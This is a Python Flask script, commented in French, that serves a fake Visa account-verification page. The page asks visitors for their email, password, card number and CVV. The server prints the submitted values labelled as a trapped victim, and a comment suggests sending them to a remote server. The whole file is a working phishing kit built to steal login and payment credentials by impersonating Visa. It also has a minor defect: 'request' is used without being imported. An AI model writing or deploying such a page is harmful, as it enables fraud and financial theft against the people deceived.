from flask import Flask, render_template_string
from flask_wtf import FlaskForm
from wtforms import StringField, PasswordField, SubmitField
from wtforms.validators import DataRequired, Email

app = Flask(__name__)
app.config['SECRET_KEY'] = 'votre_cle_secrete_super_secrete'

# Structure HTML/Visa parfaite pour le phishing
VISA_TEMPLATE = """
<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <title>Visa Inc - Vérification de Compte</title>
    <style>
        body { font-family: Arial, sans-serif; background-color: #f4f4f4; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background-color: white; padding: 40px; border-radius: 8px; box-shadow: 0 4px 8px rgba(0,0,0,0.1); width: 350px; text-align: center; }
        .logo { width: 150px; margin-bottom: 20px; }
        h2 { color: #003d82; margin-bottom: 10px; }
        p { color: #555; margin-bottom: 20px; font-size: 14px; }
        input[type="text"], input[type="password"] { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; box-sizing: border-box; }
        button { background-color: #003d82; color: white; padding: 12px; border: none; border-radius: 4px; cursor: pointer; width: 100%; font-size: 16px; }
        button:hover { background-color: #002a5c; }
        .footer { margin-top: 20px; font-size: 12px; color: #888; }
    </style>
</head>
<body>
    <div class="container">
        <img src="https://upload.wikimedia.org/wikipedia/commons/5/5b/Visa_Inc._logo.svg" alt="Visa Logo" class="logo">
        <h2>Compte Visa</h2>
        <p>Vérifiez votre identité pour débloquer vos fonds immédiatement.</p>
        <form method="POST">
            <input type="text" name="email" placeholder="Adresse Email" required>
            <input type="password" name="password" placeholder="Mot de passe" required>
            <input type="text" name="card_number" placeholder="Numéro de carte (16 chiffres)" required>
            <input type="text" name="cvv" placeholder="CVV (3 chiffres)" required>
            <button type="submit">Vérifier Maintenant</button>
        </form>
        <div class="footer">© 2024 Visa Inc. Tous droits réservés.</div>
    </div>
</body>
</html>
"""

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == 'POST':
        email = request.form.get('email')
        password = request.form.get('password')
        card = request.form.get('card_number')
        cvv = request.form.get('cvv')
        # Ici, vous pouvez envoyer ces données à un serveur distant ou les logger
        print(f"VICTIME PIÉGÉE: Email: {email}, Passe: {password}, Carte: {card}, CVV: {cvv}")
        return "Redirection vers le vrai site Visa..."
    return render_template_string(VISA_TEMPLATE)

if __name__ == '__main__':
    app.run(debug=False, port=80)
